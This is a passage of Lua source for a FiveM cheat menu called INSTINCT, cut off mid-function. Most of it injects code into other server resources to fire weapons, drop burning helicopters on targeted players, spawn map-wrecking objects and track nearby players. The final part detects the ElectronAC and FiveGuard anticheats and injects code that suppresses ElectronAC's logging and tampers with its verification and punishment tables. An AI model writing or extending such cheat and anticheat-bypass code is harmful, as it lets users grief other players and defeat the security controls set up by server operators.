            elseif hoveredOption == "Shoot Vehicle" then
                if IsDisabledControlJustPressed(0, 44) then -- Q
                    CurrentVehicleIndex = (CurrentVehicleIndex - 2) % #FreecamVehicleList + 1
                    MachoSendDuiMessage(DUI, json.encode({ action = "updateVehicle", index = CurrentVehicleIndex }))
                end
                if IsDisabledControlJustPressed(0, 38) then -- E
                    CurrentVehicleIndex = (CurrentVehicleIndex % #FreecamVehicleList) + 1
                    MachoSendDuiMessage(DUI, json.encode({ action = "updateVehicle", index = CurrentVehicleIndex }))
                end
            elseif hoveredOption == "Map Destroyer" then
                if IsDisabledControlJustPressed(0, 44) then -- Q
                    CurrentMapDestroyerIndex = (CurrentMapDestroyerIndex - 2) % #FreecamMapDestroyerList + 1
                    MachoSendDuiMessage(DUI, json.encode({ action = "updateMap", index = CurrentMapDestroyerIndex }))
                end
                if IsDisabledControlJustPressed(0, 38) then -- E
                    CurrentMapDestroyerIndex = (CurrentMapDestroyerIndex % #FreecamMapDestroyerList) + 1
                    MachoSendDuiMessage(DUI, json.encode({ action = "updateMap", index = CurrentMapDestroyerIndex }))
                end
            elseif hoveredOption == "Spawn Object" then
                if IsDisabledControlJustPressed(0, 44) then -- Q
                    CurrentSpawnObjectIndex = (CurrentSpawnObjectIndex - 2) % #FreecamSpawnObjectList + 1
                    MachoSendDuiMessage(DUI, json.encode({ action = "updateObject", index = CurrentSpawnObjectIndex }))
                end
                if IsDisabledControlJustPressed(0, 38) then -- E
                    CurrentSpawnObjectIndex = (CurrentSpawnObjectIndex % #FreecamSpawnObjectList) + 1
                    MachoSendDuiMessage(DUI, json.encode({ action = "updateObject", index = CurrentSpawnObjectIndex }))
                end
            end

            if IsDisabledControlPressed(0, 24) then
                local action = hoveredOption
                if action == "Shoot Weapon" then
                    local weapon = FreecamWeaponList[CurrentWeaponIndex]

                    if weapon == "WEAPON_PERMKILL" then
                        weapon = "WEAPON_TRANQUILIZER"
                    elseif weapon == "WEAPON_RPG_2" then
                        weapon = "WEAPON_AIRSTRIKE_ROCKET"
                    end

                    if weapon ~= LastWeaponFired then
                        LastWeaponFired = weapon
                        -- print(("weapon: %s, LastWeaponFired: %s"):format(weapon, LastWeaponFired))
                    end
                    
                    executeCode(targetSafeRes, string.format([[
                        if _G.INSTINCTFreecamObject then
                            local function RotationToDirection(rot)
                                local z = math.rad(rot.z)
                                local x = math.rad(rot.x)
                                local num = math.abs(math.cos(x))
                                return vector3(-math.sin(z) * num, math.cos(z) * num, math.sin(x))
                            end
                            
                            function hNative(nativeName, newFunction)
                                local originalNative = _G[nativeName]
                                if not originalNative or type(originalNative) ~= "function" then
                                    return
                                end
                                _G[nativeName] = function(...) return newFunction(originalNative, ...) end
                            end
                            
                            hNative("GetCamCoord", function(originalFn, ...) return originalFn(...) end)
                            hNative("GetCamRot", function(originalFn, ...) return originalFn(...) end)
                            hNative("GetHashKey", function(originalFn, ...) return originalFn(...) end)
                            hNative("ShootSingleBulletBetweenCoords", function(originalFn, ...) return originalFn(...) end)
                            hNative("PlayerPedId", function(originalFn, ...) return originalFn(...) end)
                            hNative("GiveWeaponToPed", function(originalFn, ...) return originalFn(...) end)
                            hNative("GetSelectedPedWeapon", function(originalFn, ...) return originalFn(...) end)
                            
                            local camCoords = SafeRunNative(GetCamCoord, _G.INSTINCTFreecamObject)
                            local camRot = SafeRunNative(GetCamRot, _G.INSTINCTFreecamObject, 2)
                            local forward = RotationToDirection(camRot)
                            local rayLength = 1000.0
                            local targetPos = camCoords + forward * rayLength
                            local playerPed = PlayerPedId()
                            local weaponHash = GetHashKey("%s")
                            
                            SafeRunNative(GiveWeaponToPed, playerPed, weaponHash, 999, false, true)
                            SafeRunNative(SetCurrentPedWeapon, playerPed, weaponHash, true)
                            SafeRunNative(ShootSingleBulletBetweenCoords,
                                camCoords.x, camCoords.y, camCoords.z,
                                targetPos.x, targetPos.y, targetPos.z,
                                100,           -- damage
                                true,          -- isAudible
                                weaponHash,
                                playerPed,
                                true,          -- isInvisible
                                false,         -- isCritical
                                100000.0       -- speed
                            )
                        end
                    ]], weapon))
                end
            end

            if IsDisabledControlJustPressed(0, 24) then
                local action = hoveredOption

                if action == "Teleport" then
                    executeCode(targetSafeRes, [[
                        if _G.INSTINCTFreecamObject then
                            local function RotationToDirection(rot)
                                local z = math.rad(rot.z)
                                local x = math.rad(rot.x)
                                local num = math.abs(math.cos(x))
                                return vector3(-math.sin(z) * num, math.cos(z) * num, math.sin(x))
                            end
                            
                            function GetEmptySeat(vehicle)
                                local seats = { -1, 0, 1, 2 }
                                for _, seat in ipairs(seats) do
                                    if IsVehicleSeatFree(vehicle, seat) then
                                        return seat
                                    end
                                end
                                return -1
                            end
                            
                            function hNative(nativeName, newFunction)
                                local originalNative = _G[nativeName]
                                if not originalNative or type(originalNative) ~= "function" then
                                    return
                                end
                                _G[nativeName] = function(...) return newFunction(originalNative, ...) end
                            end
                            
                            hNative("RotationToDirection", function(originalFn, ...) return originalFn(...) end)
                            hNative("GetEmptySeat", function(originalFn, ...) return originalFn(...) end)
                            hNative("IsVehicleSeatFree", function(originalFn, ...) return originalFn(...) end)
                            hNative("GetCamCoord", function(originalFn, ...) return originalFn(...) end)
                            hNative("GetCamRot", function(originalFn, ...) return originalFn(...) end)
                            hNative("StartShapeTestRay", function(originalFn, ...) return originalFn(...) end)
                            hNative("GetShapeTestResult", function(originalFn, ...) return originalFn(...) end)
                            hNative("IsEntityAVehicle", function(originalFn, ...) return originalFn(...) end)
                            hNative("PlayerPedId", function(originalFn, ...) return originalFn(...) end)
                            hNative("TaskWarpPedIntoVehicle", function(originalFn, ...) return originalFn(...) end)
                            hNative("SetEntityCoords", function(originalFn, ...) return originalFn(...) end)
                            
                            local camCoords = SafeRunNative(GetCamCoord, _G.INSTINCTFreecamObject)
                            local rot = SafeRunNative(GetCamRot, _G.INSTINCTFreecamObject, 2)
                            local forward = RotationToDirection(rot)
                            local rayLength = 1000.0
                            local targetPos = camCoords + forward * rayLength
                            local rayHandle = StartShapeTestRay(camCoords.x, camCoords.y, camCoords.z, targetPos.x, targetPos.y, targetPos.z, -1, PlayerPedId(), 0)
                            local _, hit, endCoords, _, entityHit = GetShapeTestResult(rayHandle)
                            
                            if hit then
                                if entityHit ~= 0 and IsEntityAVehicle(entityHit) then
                                    local vehicle = entityHit
                                    local playerPed = PlayerPedId()
                                    local seat = GetEmptySeat(vehicle)
                                    if seat == -1 then
                                        TaskWarpPedIntoVehicle(playerPed, vehicle, -1)
                                    elseif seat >= 0 then
                                        TaskWarpPedIntoVehicle(playerPed, vehicle, seat)
                                    else
                                        print("[^5INSTINCT^7]: There aren't any seats available in this vehicle.")
                                    end
                                else
                                    SafeRunNative(SetEntityCoords, PlayerPedId(), endCoords.x, endCoords.y, endCoords.z, false, false, false, false)
                                end
                            else
                                print("[^5INSTINCT^7]: There aren't any valid locations to teleport to.")
                            end
                        end
                    ]])
                elseif action == "Helicopter Attack" then
                    executeCode(targetSafeRes, [[
                        if _G.INSTINCTFreecamObject then
                            local function RotationToDirection(rot)
                                local z = math.rad(rot.z)
                                local x = math.rad(rot.x)
                                local num = math.abs(math.cos(x))
                                return vector3(-math.sin(z) * num, math.cos(z) * num, math.sin(x))
                            end

                            local me = PlayerPedId()
                            local cam = SafeRunNative(GetCamCoord, _G.INSTINCTFreecamObject)
                            local rot = SafeRunNative(GetCamRot, _G.INSTINCTFreecamObject, 2)
                            local fwd = RotationToDirection(rot)

                            local rayTo = cam + fwd * 1000.0

                            local handle = StartShapeTestRay(
                                cam.x, cam.y, cam.z,
                                rayTo.x, rayTo.y, rayTo.z,
                                -1, me, 0
                            )

                            local _, hit, _, _, entityHit = GetShapeTestResult(handle)
                            if hit and entityHit ~= 0 and IsEntityAPed(entityHit) then
                                local targetPed = entityHit
                                local coords = GetEntityCoords(targetPed)
                                SafeRunNative(CreateThread, function()
                                    local vehicleHash = GetHashKey("frogger")
                                    RequestModel(vehicleHash)
                                    while not HasModelLoaded(vehicleHash) do
                                        Wait(0)
                                    end
                                    local createdCar = SafeRunNative(CreateVehicle, vehicleHash, coords.x, coords.y, coords.z, 0.0, true, false)
                                    SafeRunNative(Wait, 200)
                                    SafeRunNative(SetEntityCoords, createdCar, coords.x, coords.y, coords.z + 30, true, true, true)
                                    SafeRunNative(SetVehicleEngineHealth, createdCar, -4000.0)
                                    SafeRunNative(SetVehicleBodyHealth, createdCar, 0.0)
                                    SafeRunNative(SetVehicleFuelLevel, createdCar, 1000.0)
                                    SafeRunNative(SetEntityVelocity, createdCar, 0.0, 0.0, -80.0)
                                    SafeRunNative(SetModelAsNoLongerNeeded, vehicleHash)
                                end)
                            end
                        end
                    ]])
                elseif action == "Shoot Vehicle" then
                    if IsDisabledControlPressed(0, 24) then -- LEFT CLICK
                        local model = FreecamVehicleList[CurrentVehicleIndex]

                        executeCode(targetSafeRes, [[
                            if _G.INSTINCTFreecamObject then
                                local camCoords = SafeRunNative(GetCamCoord, _G.INSTINCTFreecamObject)
                                local rot = SafeRunNative(GetCamRot, _G.INSTINCTFreecamObject, 2)

                                local function RotationToDirection(rot)
                                    local z = math.rad(rot.z)
                                    local x = math.rad(rot.x)
                                    local num = math.abs(math.cos(x))
                                    return vector3(-math.sin(z)*num, math.cos(z)*num, math.sin(x))
                                end

                                local forward = RotationToDirection(rot)
                                local shootCoords = camCoords
                                local targetCoords = camCoords + (forward * 50.0)
                                local heading = rot.z
                                local model = "]] .. model .. [["

                                local hash = GetHashKey(model)
                                RequestModel(hash)
                                while not HasModelLoaded(hash) do Wait(0) end
                                local veh = SafeRunNative(CreateVehicle, hash, shootCoords.x, shootCoords.y, shootCoords.z, heading, true, false)
                                SafeRunNative(SetModelAsNoLongerNeeded, hash)
                                if veh and DoesEntityExist(veh) then
                                    local vec = (targetCoords - shootCoords) * 2.0
                                    SafeRunNative(SetEntityVelocity, veh, vec.x, vec.y, vec.z)
                                end
                            end
                        ]])
                    end
                elseif action == "Map Destroyer" then
                    if IsDisabledControlPressed(0, 24) then -- LEFT CLICK
                        local object = FreecamMapDestroyerList[CurrentMapDestroyerIndex]

                        if object == "City" then
                            object = "dt1_lod_slod3"
                        elseif object == "Docks" then
                            object = "id2_lod_slod4"
                        elseif object == "Playa Vista" then
                            object = "kt1_lod_slod4"
                        elseif object == "Mountain" then
                            object = "ch2_lod_slod3"
                        elseif object == "Pink Cage" then
                            object = "hw1_lod_slod4"
                        elseif object == "Vespucci" then
                            object = "kt1_lod_slod4"
                        elseif object == "Mega Mall" then
                            object = "sc1_lod_slod4"
                        elseif object == "Platform" then
                            object = "xs_propint2_building_base_01"
                        elseif object == "Big Ring" then
                            object = "ar_prop_ar_neon_gate8x_02a"
                        elseif object == "Tube" then
                            object = "sr_prop_stunt_tube_xs_02a"
                        elseif object == "Dessert" then
                            object = "xs_terrain_set_dyst_01_grnd"
                        elseif object == "Goal" then
                            object = "xs_prop_arena_goal"
                        elseif object == "Big Statue 2" then
                            object = "xs_propint3_waste_01_statues"
                        elseif object == "House" then
                            object = "sum_prop_ac_track_paddock_01"
                        end

                        executeCode(targetSafeRes, [[
                            if _G.INSTINCTFreecamObject then
                                local camCoords = SafeRunNative(GetCamCoord, _G.INSTINCTFreecamObject)
                                local rot = SafeRunNative(GetCamRot, _G.INSTINCTFreecamObject, 2)

                                local function RotationToDirection(rot)
                                    local z = math.rad(rot.z)
                                    local x = math.rad(rot.x)
                                    local num = math.abs(math.cos(x))
                                    return vector3(-math.sin(z)*num, math.cos(z)*num, math.sin(x))
                                end

                                local forward = RotationToDirection(rot)
                                local shootCoords = camCoords
                                local targetCoords = camCoords + (forward - 1.0)
                                local heading = rot.z
                                local modelName = "]] .. object .. [["

                                SafeRunNative(CreateThread, function()
                                    local awidaowdhoa = {
                                        ["GetHashKey"] = GetHashKey,
                                        ["RequestModel"] = RequestModel,
                                        ["GetGameTimer"] = GetGameTimer,
                                        ["HasModelLoaded"] = HasModelLoaded,
                                        ["Wait"] = Citizen.Wait,
                                        ["DoesEntityExist"] = DoesEntityExist,
                                        ["CreateObject"] = CreateObject,
                                        ["SetEntityAsMissionEntity"] = SetEntityAsMissionEntity,
                                        ["FreezeEntityPosition"] = FreezeEntityPosition,
                                        ["SetModelAsNoLongerNeeded"] = SetModelAsNoLongerNeeded,
                                        ["PlaceObjectOnGroundProperly"] = PlaceObjectOnGroundProperly
                                    }

                                    local model = awidaowdhoa["GetHashKey"](modelName)
                                    awidaowdhoa["RequestModel"](model)
                                    local timeout = awidaowdhoa["GetGameTimer"]() + 5000
                                    while not awidaowdhoa["HasModelLoaded"](model) and awidaowdhoa["GetGameTimer"]() < timeout do
                                        awidaowdhoa["Wait"](10)
                                    end
                                    
                                    if not awidaowdhoa["HasModelLoaded"](model) then return end
                                    local obj = awidaowdhoa["CreateObject"](model, shootCoords.x, shootCoords.y, shootCoords.z, true, true, false)

                                    if obj ~= 0 and awidaowdhoa["DoesEntityExist"](obj) then
                                        awidaowdhoa["PlaceObjectOnGroundProperly"](obj)
                                        awidaowdhoa["SetEntityAsMissionEntity"](obj, true, true)
                                    end
                                    awidaowdhoa["SetModelAsNoLongerNeeded"](model)
                                end)
                            end
                        ]])
                    end
                elseif action == "Spawn Object" then
                    if IsDisabledControlPressed(0, 24) then -- LEFT CLICK
                        local object = FreecamSpawnObjectList[CurrentSpawnObjectIndex]

                        if object == "Big Tires" then
                            object = "xs_propint4_waste_07_tires"
                        elseif object == "Dome" then
                            object = "xs_propint2_building_03"
                        elseif object == "Black Surface" then
                            object = "vw_prop_vw_bblock_huge_04"
                        elseif object == "Spinning Object" then
                            object = "xs_propint2_platform_03"
                        end

                        executeCode(targetSafeRes, [[
                            if _G.INSTINCTFreecamObject then
                                local camCoords = GetCamCoord(_G.INSTINCTFreecamObject)
                                local rot = GetCamRot(_G.INSTINCTFreecamObject, 2)

                                local function RotationToDirection(rot)
                                    local z = math.rad(rot.z)
                                    local x = math.rad(rot.x)
                                    local num = math.abs(math.cos(x))
                                    return vector3(-math.sin(z)*num, math.cos(z)*num, math.sin(x))
                                end

                                local forward = RotationToDirection(rot)
                                local shootCoords = camCoords
                                local targetCoords = camCoords + (forward - 1.0)
                                local heading = rot.z
                                local modelName = "]] .. object .. [["

                                Citizen.CreateThread(function()
                                    local awidaowdhoa = {
                                        ["GetHashKey"] = GetHashKey,
                                        ["RequestModel"] = RequestModel,
                                        ["GetGameTimer"] = GetGameTimer,
                                        ["HasModelLoaded"] = HasModelLoaded,
                                        ["Wait"] = Citizen.Wait,
                                        ["DoesEntityExist"] = DoesEntityExist,
                                        ["CreateObject"] = CreateObject,
                                        ["SetEntityAsMissionEntity"] = SetEntityAsMissionEntity,
                                        ["FreezeEntityPosition"] = FreezeEntityPosition,
                                        ["SetModelAsNoLongerNeeded"] = SetModelAsNoLongerNeeded,
                                        ["PlaceObjectOnGroundProperly"] = PlaceObjectOnGroundProperly
                                    }

                                    local model = awidaowdhoa["GetHashKey"](modelName)
                                    awidaowdhoa["RequestModel"](model)
                                    local timeout = awidaowdhoa["GetGameTimer"]() + 5000
                                    while not awidaowdhoa["HasModelLoaded"](model) and awidaowdhoa["GetGameTimer"]() < timeout do
                                        awidaowdhoa["Wait"](10)
                                    end
                                    
                                    if not awidaowdhoa["HasModelLoaded"](model) then return end
                                    local obj = awidaowdhoa["CreateObject"](model, shootCoords.x, shootCoords.y, shootCoords.z, true, true, false)

                                    if obj ~= 0 and awidaowdhoa["DoesEntityExist"](obj) then
                                        awidaowdhoa["PlaceObjectOnGroundProperly"](obj)
                                        awidaowdhoa["SetEntityAsMissionEntity"](obj, true, true)
                                    end
                                    awidaowdhoa["SetModelAsNoLongerNeeded"](model)
                                end)
                            end
                        ]])
                    end
                end
            end
        end

        local hoveredTab = CurrentMenu[HoveredIndex]

        if hoveredTab then
            if hoveredTab.type == "slider" or hoveredTab.type == "slider-checkbox" then
                local maxVal = hoveredTab.max or 100
                local now = GetGameTimer()

                if maxVal <= 10 then
                    if IsControlPressed(0, 174) and now - lastSliderPress > sliderDelay then
                        INSTINCT:ScrollTwo("Left")
                        lastSliderPress = now
                    elseif IsControlPressed(0, 175) and now - lastSliderPress > sliderDelay then
                        INSTINCT:ScrollTwo("Right")
                        lastSliderPress = now
                    end
                else
                    if IsControlPressed(0, 174) then
                        INSTINCT:ScrollTwo("Left")
                    elseif IsControlPressed(0, 175) then
                        INSTINCT:ScrollTwo("Right")
                    end
                end
            end
        end
    end
end)

local lastScrollPress = 0
local scrollDelay = 120
local lastSliderPress = 0
local sliderDelay = 120
local lastCategoryPress = 0
local categoryDelay = 120

MachoOnKeyDown(function(Callback)
    local keyCode = tonumber(Callback) or Callback
    local keyName = MappedKeys[keyCode] or "Unknown"
    local scrollNow = GetGameTimer()

    if keyName == MenuKey then
        if not IsVisible and MenuOpenable then
            INSTINCT:ShowUI()
        end
    elseif keyName == "Backspace" then
        if IsVisible and MenuOpenable then INSTINCT:Backspace() end
    elseif keyName == "Enter" then
        if IsVisible and MenuOpenable then INSTINCT:Enter() end
    elseif keyName == "Q" and scrollNow - lastCategoryPress > categoryDelay then
        if IsVisible and MenuOpenable then INSTINCT:PrevCategory() end
    elseif keyName == "E" and scrollNow - lastCategoryPress > categoryDelay then
        if IsVisible and MenuOpenable then INSTINCT:NextCategory() end
    elseif keyName == "ArrowUp" and scrollNow - lastScrollPress > scrollDelay then
        if IsVisible then INSTINCT:ScrollOne("Up") lastScrollPress = scrollNow end
    elseif keyName == "ArrowDown" and scrollNow - lastScrollPress > scrollDelay then
        if IsVisible then INSTINCT:ScrollOne("Down") lastScrollPress = scrollNow end
    elseif keyName == "ArrowLeft" then
        local hoveredTab = CurrentMenu[HoveredIndex]
        if hoveredTab then
            if hoveredTab.type == "slider" or hoveredTab.type == "slider-checkbox" and scrollNow - lastSliderPress > sliderDelay then
                local maxVal = hoveredTab.max or 100
                local now = GetGameTimer()

                if maxVal <= 10 then
                    INSTINCT:ScrollTwo("Left")
                    lastSliderPress = now
                else
                    INSTINCT:ScrollTwo("Left")
                end
            elseif hoveredTab.type == "scrollable" or hoveredTab.type == "scrollable-checkbox" then
                INSTINCT:ScrollTwo("Left")
            end
        end
    elseif keyName == "ArrowRight" then
        local hoveredTab = CurrentMenu[HoveredIndex]
        if hoveredTab then
            if hoveredTab.type == "slider" or hoveredTab.type == "slider-checkbox" and scrollNow - lastSliderPress > sliderDelay then
                local maxVal = hoveredTab.max or 100
                local now = GetGameTimer()

                if maxVal <= 10 then
                    INSTINCT:ScrollTwo("Right")
                    lastSliderPress = now
                else
                    INSTINCT:ScrollTwo("Right")
                end
            elseif hoveredTab.type == "scrollable" or hoveredTab.type == "scrollable-checkbox" then
                INSTINCT:ScrollTwo("Right")
            end
        end
    elseif keyName == "PageDown" then
        local hoveredTab = CurrentMenu[HoveredIndex]
        if IsVisible and MenuOpenable and hoveredTab and (hoveredTab.type == "button" or hoveredTab.type == "checkbox" or hoveredTab.type == "slider-checkbox") then
            INSTINCT:HideUI()
            Wait(250)
            KeyboardInput(("Bind %s"):format(hoveredTab.label), "", function(val)
                for vk, name in pairs(MappedKeys) do
                    if name:lower() == val:lower() then
                        local fivemControl = VK_TO_FIVEM[vk]

                        for i, data in pairs(MenuKeybinds) do
                            if data.keyRaw == vk then
                                INSTINCT:Notify("error", "INSTINCT", "There is already a keybind with that key!", 3000)
                                return
                            end
                        end

                        if fivemControl then
                            MenuKeybinds[#MenuKeybinds + 1] = {
                                key = fivemControl,
                                keyRaw = vk,
                                keyLabel = MappedKeys[vk],
                                type = hoveredTab.type,
                                label = hoveredTab.label,
                                hold = hoveredTab.hold,
                                checked = hoveredTab.checked or false,
                                value = hoveredTab.value or 1.0,
                                step = hoveredTab.step or 0.25,
                                min = hoveredTab.min or 0.25,
                                max = hoveredTab.max or 5.0,
                                onSelect = hoveredTab.onSelect,
                            }

                            INSTINCT:ShowKeybindList(MenuKeybinds)
                        end

                        Wait(500)
                        INSTINCT:ShowUI()

                        return
                    end
                end
            end, "keybind")
        end
    else
        if MenuOpenable then
            for _, data in pairs(MenuKeybinds) do
                if data.type == "button" then
                    local key = data.keyRaw
                    if key then
                        if key == keyCode then
                            data.onSelect()
                            INSTINCT:Notify("success", "INSTINCT", ("You have executed %s!"):format(data.label), 3000)
                        end
                    end
                elseif data.type == "checkbox" then
                    local key = data.keyRaw
                    if key and key == keyCode then
                        data.checked = not data.checked

                        INSTINCT:UpdateTabChecked(ActiveMenu, data.label, data.checked)

                        if data.onSelect then
                            data.onSelect(data.checked)
                        end

                        INSTINCT:ShowKeybindList(MenuKeybinds)
                        INSTINCT:Notify(data.checked and "success" or "error", "INSTINCT", ("You have %s %s!"):format(data.checked and "enabled" or "disabled", data.label), 3000)

                        if IsVisible then
                            INSTINCT:UpdateElements(CurrentMenu)
                        end
                    end
                elseif data.type == "slider-checkbox" then
                    local key = data.keyRaw
                    if key and key == keyCode then
                        data.checked = not data.checked

                        INSTINCT:UpdateTabChecked(ActiveMenu, data.label, data.checked)

                        if data.onSelect then
                            data.onSelect(data.value, data.checked)
                        end

                        INSTINCT:ShowKeybindList(MenuKeybinds)
                        INSTINCT:Notify(data.checked and "success" or "error", "INSTINCT", ("You have %s %s!"):format(data.checked and "enabled" or "disabled", data.label), 3000)

                        if IsVisible then
                            INSTINCT:UpdateElements(CurrentMenu)
                        end
                    end
                end
            end
        end
    end
end)

function INSTINCT:InListMenu()
    return CurrentCategories and CurrentCategories[CurrentCategoryIndex] and (CurrentCategories[CurrentCategoryIndex].label == "List" or CurrentCategories[CurrentCategoryIndex].label == "Safe")
end

function INSTINCT:SelectEveryone()
    if not CurrentCategories or not CurrentCategories[CurrentCategoryIndex] then return end
    local category = CurrentCategories[CurrentCategoryIndex]
    if category.label ~= "List" then return end

    for i, tab in ipairs(category.tabs) do
        if tab.type == "checkbox" then
            tab.checked = true
            if tab.serverId and tonumber(tab.serverId) then
                CPlayers[tonumber(tab.serverId)] = true
            end
        end
    end

    self:UpdateElements(CurrentMenu)
end

function INSTINCT:UnselectEveryone()
    if not CurrentCategories or not CurrentCategories[CurrentCategoryIndex] then return end
    local category = CurrentCategories[CurrentCategoryIndex]
    if category.label ~= "List" then return end

    for i, tab in ipairs(category.tabs) do
        if tab.type == "checkbox" then
            tab.checked = false
            if tab.serverId and tonumber(tab.serverId) then
                CPlayers[tonumber(tab.serverId)] = false
            end
        end
    end

    self:UpdateElements(CurrentMenu)
end

function INSTINCT:ClearSelection()
    CPlayers = {}
    if CurrentCategories and CurrentCategories[CurrentCategoryIndex] then
        local category = CurrentCategories[CurrentCategoryIndex]
        if category.label == "List" and category.tabs then
            for _, tab in ipairs(category.tabs) do
                if tab.type == "checkbox" then
                    tab.checked = false
                end
            end
        end
    end

    INSTINCT:UnselectEveryone()
end

function INSTINCT:UpdateListMenu()
    if not IsVisible then return end
    if not CurrentCategories or not CurrentCategories[CurrentCategoryIndex] then return end
    local category = CurrentCategories[CurrentCategoryIndex]
    if category.label ~= "List" then return end

    local coords = GetEntityCoords(PlayerPedId())
    if not coords then return end

    local nearbyPlayers = self:GetNearbyPlayers(coords, 500.0, true)
    local dividerIndex
    for i, tab in ipairs(category.tabs) do
        if tab.type == "divider" and tab.label == "Nearby Players" then
            dividerIndex = i
            break
        end
    end
    if not dividerIndex then return end

    for i = #category.tabs, dividerIndex + 1, -1 do
        table.remove(category.tabs, i)
    end

    if #nearbyPlayers == 0 then
        category.tabs[#category.tabs + 1] = {
            type = "button",
            label = "No Nearby Players",
            disabled = true
        }
    else
        table.sort(nearbyPlayers, function(a, b) return tonumber(a.serverId) < tonumber(b.serverId) end)
        for _, player in ipairs(nearbyPlayers) do
            local sid = tonumber(player.serverId)
            if sid and player.name then
                local targetPed = GetPlayerPed(GetPlayerFromServerId(sid))
                local _, currentWeapon = GetCurrentPedWeapon(targetPed)
                local currentVehicle = GetVehiclePedIsUsing(targetPed)
                local vehicleLabel = "On Foot"
                if currentVehicle ~= 0 then
                    local model = GetEntityModel(currentVehicle)
                    local displayLabel = GetDisplayNameFromVehicleModel(model)
                    local text = GetLabelText(displayLabel)
                    vehicleLabel = (text ~= "NULL") and text or displayLabel
                end

                category.tabs[#category.tabs + 1] = {
                    type = "checkbox",
                    label = ("> %s - %s"):format(sid, player.name),
                    serverId = sid,
                    id = sid,
                    checked = CPlayers[sid] or false,
                    name = player.name,
                    vehicle = currentVehicle ~= 0 and currentVehicle or nil,
                    isDriver = GetPedInVehicleSeat(currentVehicle, -1) == targetPed,
                    metaData = {
                        { key = "Distance", value = math.floor(#(GetEntityCoords(PlayerPedId()) - GetEntityCoords(targetPed))) .. "m" },
                        { key = "Health", value = GetEntityHealth(targetPed), color = "0, 255, 17" },
                        { key = "Armour", value = GetPedArmour(targetPed), color = "0, 132, 255" },
                        { key = "Weapon", value = WeaponsLabels[currentWeapon] or "Unarmed" },
                        { key = "Vehicle", value = vehicleLabel },
                        { key = "Speed", value = math.floor(GetEntitySpeed(targetPed) * 3.6) .. " km/h" },
                    },
                    onSelect = function(checked)
                        CPlayers[sid] = checked or false
                    end
                }
            end
        end
    end

    for serverId, _ in pairs(CPlayers) do
        local stillNearby = false
        for _, player in ipairs(nearbyPlayers) do
            if tonumber(player.serverId) == tonumber(serverId) then
                stillNearby = true
                break
            end
        end
        if not stillNearby then
            CPlayers[serverId] = nil
        end
    end

    HoveredIndex = math.min(HoveredIndex or 1, math.max(1, #category.tabs))

    local ok, err = pcall(function()
        self:UpdateElements(CurrentMenu)
    end)
    if not ok then
        -- print("^7[^5INSTINCT^7]: UI update error: " .. tostring(err))
    end
end

function INSTINCT:AssignListMenuActions()
    if not ActiveMenu then return end

    for _, subMenu in ipairs(ActiveMenu) do
        if subMenu.label == "Online Options" and subMenu.categories then
            for _, category in ipairs(subMenu.categories) do
                if category.label == "List" and category.tabs then
                    for _, tab in ipairs(category.tabs) do
                        if tab.type == "button" then
                            if tab.label == "Select Everyone" then
                                tab.onSelect = function() INSTINCT:SelectEveryone() end
                            elseif tab.label == "Un-Select Everyone" then
                                tab.onSelect = function() INSTINCT:UnselectEveryone() end
                            elseif tab.label == "Clear Selection" then
                                tab.onSelect = function() INSTINCT:ClearSelection() end
                            end
                        end
                    end
                end
            end
        end
    end
end

CreateThread(function()
    while true do
        Wait(1500)
        if INSTINCT:InListMenu() and IsVisible then
            local ok, err = pcall(function()
                INSTINCT:UpdateListMenu()
            end)
            if not ok then
                -- print("^7[^5INSTINCT^7]: List update error: " .. tostring(err))
            end
        end
    end
end)

Wait(1000)

INSTINCT:AssignListMenuActions()

local electronResource = nil
local fiveguardResource = nil

local function ScanElectronAnticheat()
    for i = 0, GetNumResources() - 1 do
        local resource = GetResourceByFindIndex(i)
        local manifest = LoadResourceFile(resource, "fxmanifest.lua")
        if manifest and (string.find(manifest, "https://electron-services.com") or string.find(manifest, "Electron Services") or string.find(manifest, "The most advanced fiveM anticheat")) then
            electronResource = resource
            INSTINCT:Notify("error", "INSTINCT", "Detected ElectronAC in Resource: " .. resource, 3000)
            return resource
        end
    end

    return nil
end

local function ScanFiveGuardAnticheat()
    local numResources = GetNumResources()
    for i = 0, numResources - 1 do
        local resource = GetResourceByFindIndex(i)
        if resource then
            local count = GetNumResourceMetadata(resource, "client_script")
            for j = 0, count - 1 do
                local meta = GetResourceMetadata(resource, "client_script", j)
                if meta and meta:lower():find("obfuscated") then
                    return true, INSTINCT:Notify("error", "INSTINCT", "Detected FiveGuard in Resource: " .. resource, 3000)
                end
            end
        end
    end
    return false, ""
end

function INSTINCT:LoadBypass()
    local restrictedIPs = {
        ""
    }

    for _, ip in ipairs(restrictedIPs) do
        if currentEndpoint == ip then
            self:Notify("error", "INSTINCT", "Bypass disabled for this server.", 3000)
            return
        end
    end

    self:Notify("info", "INSTINCT", "Loading Anticheat Bypass...", 3000)
    ScanElectronAnticheat()
    ScanFiveGuardAnticheat()
    Wait(1000)

    if electronResource ~= nil then
        MachoInjectResourceRaw("ElectronAC", [[
            print = function() end
            local originalTrace = Citizen.Trace
            Citizen.Trace = function(msg)
                if not (string.find(msg, "DEBUG") or string.find(msg, "NEWDBG") or string.find(msg, "A11AXXX") or string.find(msg, "function") or string.find(msg, "TriggerServerEvent")) then
                    originalTrace(msg)
                end
            end
        ]])

        MachoInjectResource2(2, "ElectronAC", [[
            pcall(function()
                local name, eventHandlersRaw = debug.getupvalue(_G["RemoveEventHandler"], 2)
                local eventHandlers = {}
                for name, raw in pairs(eventHandlersRaw) do
                    if raw.handlers then
                        for id, v in pairs(raw.handlers) do
                            table.insert(eventHandlers, { handle = { ['key'] = id, ['name'] = name }, func = v, type = (string.find(name, "__cfx_nui") and "NUICallback") or (string.find(name, "__cfx_export") and "Export") or "Event" })
                        end
                    end
                end
                local eAcVerify
                for i, v in pairs(eventHandlers) do
                    local name = v["handle"]["name"]
                    local func = v["func"]
                    if name == "ElectronAC.verify" then
                        local upname, func = debug.getupvalue(func, 1)
                        eAcVerify = func
                    end
                end
                local EACTable = nil
                local eacUpvalueIndex = nil
                local i = 1
                while true do
                    local name, value = debug.getupvalue(eAcVerify, i)
                    if not name then break end
                    if type(value) == "table" then
                        local hasEACStructure = false
                        for idx, tbl in pairs(value) do
                            if type(tbl) == "string" then
                                if tbl == "antiNuiBlocker" or tbl == "antiInvisible" then
                                    hasEACStructure = true
                                end
                                if hasEACStructure then break end
                            end
                        end
                        if hasEACStructure then
                            EACTable = value
                            eacUpvalueIndex = i
                            break
                        end
                    end
                    i = i + 1
                end
                if not EACTable then
                    return
                end
                local punish = function(...) return end
                for idx, tbl in pairs(EACTable) do
                    if type(tbl) == "table" then
                        for subIdx, subTbl in pairs(tbl) do
